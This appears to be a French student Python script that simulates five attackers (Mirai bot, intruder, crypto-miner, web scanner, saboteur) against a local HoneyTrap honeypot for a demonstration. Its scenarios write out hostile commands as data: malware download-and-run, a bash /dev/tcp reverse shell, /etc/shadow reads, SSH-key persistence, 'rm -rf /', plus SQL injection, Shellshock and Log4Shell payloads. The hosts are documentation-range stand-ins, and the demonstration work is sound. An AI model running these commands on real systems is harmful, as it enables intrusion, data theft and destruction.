#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
==============================================================================
  Simulateur d'attaquants — outil de démonstration pour HoneyTrap
==============================================================================

  Équipe : Imen Alouani · Molka Ben Sdira · Yasmine Labassi
           ISI — Université de Tunis El Manar

  Ce script joue le rôle de l'attaquant pendant une démonstration :

  1) Mode scénario (par défaut) : 5 attaquants différents se connectent EN
     MÊME TEMPS au honeypot (preuve du multithreading), chacun avec un
     comportement typique : bot Mirai, intrus humain, crypto-mineur,
     scanner web, saboteur.

  2) Mode interactif (--interactif) : petit client TCP qui remplace telnet /
     netcat (absents par défaut sous Windows) pour taper soi-même les
     commandes.

  Les adresses sources 127.0.0.2 à 127.0.0.6 sont des adresses de bouclage :
  elles permettent de simuler plusieurs attaquants distincts sur une seule
  machine. Toutes les URL « malveillantes » utilisent des plages d'adresses
  réservées à la documentation (RFC 5737) : rien n'est contacté sur Internet.

  Usage :
    python simulateur_attaquant.py                      (les 5 scénarios)
    python simulateur_attaquant.py --scenario bot       (un seul scénario)
    python simulateur_attaquant.py --vitesse 2          (2x plus lent, pour les captures)
    python simulateur_attaquant.py --interactif --port 2323
==============================================================================
"""

from __future__ import annotations

import argparse
import json
import random
import re
import socket
import sys
import threading
import time
from pathlib import Path
from urllib.parse import quote

try:
    from rich.console import Console
    from rich.text import Text
except ImportError:
    print("[ERREUR] La librairie 'rich' est requise : pip install -r requirements.txt")
    sys.exit(1)

console = Console()
_verrou_affichage = threading.Lock()
# Séquences de négociation Telnet (IAC ...) à retirer de l'affichage.
_IAC = re.compile(rb"\xff[\xfb-\xfe].|\xff[\xf0-\xfa]", re.DOTALL)


class Attaquant:
    """Client TCP scripté qui se comporte comme un attaquant."""

    def __init__(self, nom: str, couleur: str, ip_source: str, hote: str, port: int, vitesse: float):
        self.nom, self.couleur, self.ip_source = nom, couleur, ip_source
        self.hote, self.port, self.vitesse = hote, port, vitesse
        self.sock: socket.socket | None = None
        self._invite_vue = False  # l'invite « login: » a déjà été reçue

    def journal(self, texte: str, style: str = "white") -> None:
        """Affiche une ligne préfixée par le nom de l'attaquant."""
        with _verrou_affichage:
            console.print(Text.assemble((f"[{self.nom} {self.ip_source}] ", f"bold {self.couleur}"),
                                        (texte, style)))

    def connecter(self) -> None:
        self.sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        try:
            self.sock.bind((self.ip_source, 0))  # fausse IP source sur la boucle locale
        except OSError:
            self.ip_source = "127.0.0.1"         # système qui refuse : IP par défaut
        self.sock.settimeout(0.3)
        self.sock.connect((self.hote, self.port))
        self._invite_vue = False
        self.journal(f"connexion au port {self.port}", "grey70")

    def lire(self, attendus: list[str], delai: float = 6.0, en_fin: bool = False) -> str:
        """Lit la réponse du serveur jusqu'à voir l'un des textes attendus
        (n'importe où, ou seulement à la fin de la réponse si en_fin=True)."""
        tampon = b""
        limite = time.monotonic() + delai
        while time.monotonic() < limite:
            try:
                donnees = self.sock.recv(4096)
                if not donnees:
                    break
                tampon += donnees
            except socket.timeout:
                pass
            texte = _IAC.sub(b"", tampon).decode("utf-8", "replace")
            if en_fin and any(texte.endswith(a) for a in attendus):
                return texte
            if not en_fin and any(a.lower() in texte.lower() for a in attendus):
                return texte
        return _IAC.sub(b"", tampon).decode("utf-8", "replace")

    def envoyer(self, ligne: str, masquer: bool = False) -> None:
        self.sock.sendall((ligne + "\r\n").encode("utf-8"))
        self.journal(f"> {'*' * len(ligne) if masquer else ligne}", "bright_white")

    def pause(self, minimum: float = 0.7, maximum: float = 1.5) -> None:
        time.sleep(random.uniform(minimum, maximum) * self.vitesse)

    def commande(self, ligne: str) -> str:
        """Tape une commande dans le faux shell et affiche la 1re ligne de la réponse."""
        self.pause()
        self.envoyer(ligne)
        reponse = self.lire(["# ", "$ "], delai=5, en_fin=True)
        lignes = [l.strip() for l in reponse.splitlines() if l.strip()][:-1]  # sans l'invite finale
        if lignes:
            self.journal(f"  {lignes[0][:90]}", "grey62")
        return reponse

    def login(self, invite: str, utilisateur: str, mot_de_passe: str) -> bool:
        """Saisit un identifiant et un mot de passe ; renvoie True si le shell s'ouvre."""
        if invite and not self._invite_vue:
            self.lire([invite])
        self._invite_vue = False
        self.pause(0.3, 0.8)
        self.envoyer(utilisateur)
        self.lire(["password"])
        self.pause(0.3, 0.8)
        self.envoyer(mot_de_passe, masquer=True)
        reponse = self.lire(["# ", "$ ", "login: ", "login as: "], delai=8, en_fin=True)
        succes = reponse.endswith(("# ", "$ "))
        self._invite_vue = not succes and reponse.endswith(("login: ", "login as: "))
        self.journal("accès obtenu au shell !" if succes else "échec de connexion",
                     "bold green" if succes else "yellow")
        return succes

    def fermer(self) -> None:
        if self.sock:
            self.sock.close()
            self.sock = None
        self.journal("déconnexion", "grey50")


# ----------------------------------------------------------------- scénarios

def scenario_bot(a: Attaquant) -> None:
    """Bot de type Mirai sur Telnet : dictionnaire d'identifiants puis malware."""
    a.connecter()
    for utilisateur, mot_de_passe in [("root", "vizxv"), ("admin", "7ujMko0admin")]:
        a.login("login:", utilisateur, mot_de_passe)
    a.fermer()                     # le bot change de connexion et recommence
    a.pause()
    a.connecter()
    if not a.login("login:", "root", "xc3511") and not a.login("login:", "root", "123456"):
        a.fermer()
        return
    for ligne in ["enable", "system", "shell", "/bin/busybox ECCHI", "cd /tmp",
                  "wget http://198.51.100.23/bins/mirai.x86", "chmod 777 mirai.x86",
                  "./mirai.x86 telnet.bot", "exit"]:
        a.commande(ligne)
    a.fermer()


def scenario_intrus(a: Attaquant) -> None:
    """Intrus « humain » sur le faux SSH : reconnaissance, vol d'infos, persistance."""
    a.connecter()
    a.lire(["login as:"], delai=5)
    if not a.login("", "admin", "admin"):
        a.fermer()
        return
    for ligne in ["whoami", "id", "uname -a", "cat /etc/passwd", "ls -la", "sudo su", "ls -la /root",
                  "cat /root/notes.txt", "cat /etc/shadow",
                  "echo 'ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAAB attaquant@kali' >> /root/.ssh/authorized_keys",
                  "crontab -l", "history -c", "exit"]:
        a.commande(ligne)
    a.fermer()


def scenario_mineur(a: Attaquant) -> None:
    """Crypto-mineur sur le faux SSH : vérifie le CPU puis installe XMRig."""
    a.connecter()
    a.lire(["login as:"], delai=5)
    if not a.login("", "root", "toor"):
        a.fermer()
        return
    for ligne in ["nproc", "lscpu", "free -m", "curl -s http://203.0.113.50/xmrig.sh | bash",
                  "wget http://203.0.113.50/xmrig -O /tmp/.cache", "chmod +x /tmp/.cache",
                  "nohup /tmp/.cache -o stratum+tcp://pool.example.net:3333 -u WALLET &", "exit"]:
        a.commande(ligne)
    a.fermer()


def scenario_saboteur(a: Attaquant) -> None:
    """Saboteur sur Telnet : reverse shell, effacement de traces, destruction."""
    a.connecter()
    if not a.login("login:", "root", "root"):
        a.fermer()
        return
    for ligne in ["bash -i >& /dev/tcp/203.0.113.66/4444 0>&1", "unset HISTFILE", "iptables -F",
                  "rm -rf /", "exit"]:
        a.commande(ligne)
    a.fermer()


def scenario_scanner(a: Attaquant) -> None:
    """Scanner web automatisé sur le faux serveur HTTP (1 connexion par requête)."""
    ua_nikto = "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:000123)"
    requetes = [
        ("GET", "/", ua_nikto, ""),
        ("GET", "/robots.txt", ua_nikto, ""),
        ("GET", "/.env", ua_nikto, ""),
        ("GET", "/phpmyadmin/", ua_nikto, ""),
        ("GET", "/index.php?id=" + quote("1' OR '1'='1"), "sqlmap/1.7.2#stable (https://sqlmap.org)", ""),
        ("GET", "/..%2f..%2f..%2f..%2fetc%2fpasswd", ua_nikto, ""),
        ("GET", "/search?q=" + quote("<script>alert(1)</script>"), ua_nikto, ""),
        ("GET", "/cgi-bin/status", "() { :; }; /bin/cat /etc/passwd", ""),
        ("GET", "/api/version", "${jndi:ldap://203.0.113.9/exploit}", ""),
        ("POST", "/login", "Mozilla/5.0 (X11; Linux x86_64)", "username=admin&password=admin123"),
    ]
    for methode, chemin, user_agent, corps in requetes:
        a.pause(0.4, 1.0)
        a.connecter()
        requete = (f"{methode} {chemin} HTTP/1.1\r\nHost: {a.hote}:{a.port}\r\nUser-Agent: {user_agent}\r\n"
                   f"Accept: */*\r\nConnection: close\r\n")
        if corps:
            requete += f"Content-Type: application/x-www-form-urlencoded\r\nContent-Length: {len(corps)}\r\n"
        a.sock.sendall((requete + "\r\n" + corps).encode("utf-8"))
        a.journal(f"> {methode} {chemin}", "bright_white")
        reponse = a.lire(["</html>", "\r\n\r\n"], delai=4)
        a.journal(f"  {reponse.splitlines()[0] if reponse else '(pas de réponse)'}", "grey62")
        a.sock.close()


SCENARIOS = {
    # nom : (fonction, nom affiché, couleur, IP source, clé du port)
    "bot":      (scenario_bot,      "Bot Mirai",    "red",         "127.0.0.2", "telnet"),
    "intrus":   (scenario_intrus,   "Intrus",       "magenta",     "127.0.0.3", "ssh"),
    "mineur":   (scenario_mineur,   "Crypto-mineur", "yellow",     "127.0.0.4", "ssh"),
    "scanner":  (scenario_scanner,  "Scanner web",  "cyan",        "127.0.0.5", "http"),
    "saboteur": (scenario_saboteur, "Saboteur",     "bright_red",  "127.0.0.6", "telnet"),
}


def lancer_scenarios(noms: list[str], hote: str, ports: dict, vitesse: float) -> None:
    """Démarre les scénarios demandés en parallèle, avec un léger décalage."""
    fils = []
    for rang, nom in enumerate(noms):
        fonction, libelle, couleur, ip, cle_port = SCENARIOS[nom]
        attaquant = Attaquant(libelle, couleur, ip, hote, ports[cle_port], vitesse)

        def executer(f=fonction, a=attaquant, retard=rang * 1.5 * vitesse):
            time.sleep(retard)
            try:
                f(a)
            except OSError as erreur:
                a.journal(f"erreur réseau : {erreur} (le honeypot est-il lancé ?)", "bold red")

        fil = threading.Thread(target=executer, daemon=True)
        fils.append(fil)
        fil.start()
    for fil in fils:
        fil.join()
    console.print("[bold green]✔ Simulation terminée.[/] Consultez le tableau de bord du honeypot.")


def mode_interactif(hote: str, port: int, ip_source: str | None) -> None:
    """Client TCP minimal (équivalent de netcat) pour taper soi-même les commandes."""
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    if ip_source:
        sock.bind((ip_source, 0))
    sock.connect((hote, port))
    console.print(f"[bold green]Connecté à {hote}:{port}[/] — tapez vos commandes, "
                  "« exit » ou Ctrl+C pour quitter.\n")

    def recevoir():
        while True:
            try:
                donnees = sock.recv(4096)
            except OSError:
                break
            if not donnees:
                break
            sys.stdout.write(_IAC.sub(b"", donnees).decode("utf-8", "replace"))
            sys.stdout.flush()
        console.print("\n[grey50](connexion fermée par le serveur — appuyez sur Entrée)[/]")

    threading.Thread(target=recevoir, daemon=True).start()
    try:
        for ligne in sys.stdin:
            sock.sendall(ligne.rstrip("\r\n").encode("utf-8") + b"\r\n")
    except (KeyboardInterrupt, OSError):
        pass
    finally:
        sock.close()


def main() -> int:
    for flux in (sys.stdout, sys.stderr):
        try:
            flux.reconfigure(encoding="utf-8", errors="replace")
        except (AttributeError, ValueError):
            pass
    parseur = argparse.ArgumentParser(description="Simulateur d'attaquants pour la démo de HoneyTrap "
                                                  "(Imen Alouani, Molka Ben Sdira, Yasmine Labassi).")
    parseur.add_argument("--hote", default="127.0.0.1", help="adresse du honeypot (défaut : 127.0.0.1)")
    parseur.add_argument("--scenario", nargs="+", choices=list(SCENARIOS) + ["tous"], default=["tous"],
                         help="scénario(s) à jouer (défaut : tous)")
    parseur.add_argument("--vitesse", type=float, default=1.0,
                         help="facteur de lenteur : 2 = deux fois plus lent (défaut : 1)")
    parseur.add_argument("--port-ssh", type=int)
    parseur.add_argument("--port-telnet", type=int)
    parseur.add_argument("--port-http", type=int)
    parseur.add_argument("--journaux", default="logs",
                         help="dossier de sortie du honeypot, pour lire les ports réellement ouverts "
                              "(ports_actifs.json) s'il a dû changer de port (défaut : logs)")
    parseur.add_argument("--interactif", action="store_true", help="client TCP manuel")
    parseur.add_argument("--port", type=int, help="port du mode interactif (défaut : port SSH)")
    parseur.add_argument("--ip-source", help="IP source du mode interactif (ex. 127.0.0.9)")
    args = parseur.parse_args()

    # Ports : option explicite > ports annoncés par le honeypot > ports par défaut.
    ports = {"ssh": 2222, "telnet": 2323, "http": 8080}
    try:
        annonces = json.loads((Path(args.journaux) / "ports_actifs.json").read_text("utf-8"))["ports"]
        ports.update({s: int(p) for s, p in annonces.items() if s in ports})
    except (OSError, ValueError, KeyError, TypeError):
        pass
    for service, valeur in (("ssh", args.port_ssh), ("telnet", args.port_telnet), ("http", args.port_http)):
        if valeur:
            ports[service] = valeur

    if args.interactif:
        mode_interactif(args.hote, args.port or ports["ssh"], args.ip_source)
        return 0
    noms = list(SCENARIOS) if "tous" in args.scenario else args.scenario
    console.print(f"[bold orange1]Simulation de {len(noms)} attaquant(s) vers {args.hote}[/] "
                  f"[grey70](ports SSH {ports['ssh']}, Telnet {ports['telnet']}, HTTP {ports['http']})[/]")
    lancer_scenarios(noms, args.hote, ports, max(0.1, args.vitesse))
    return 0


if __name__ == "__main__":
    sys.exit(main())
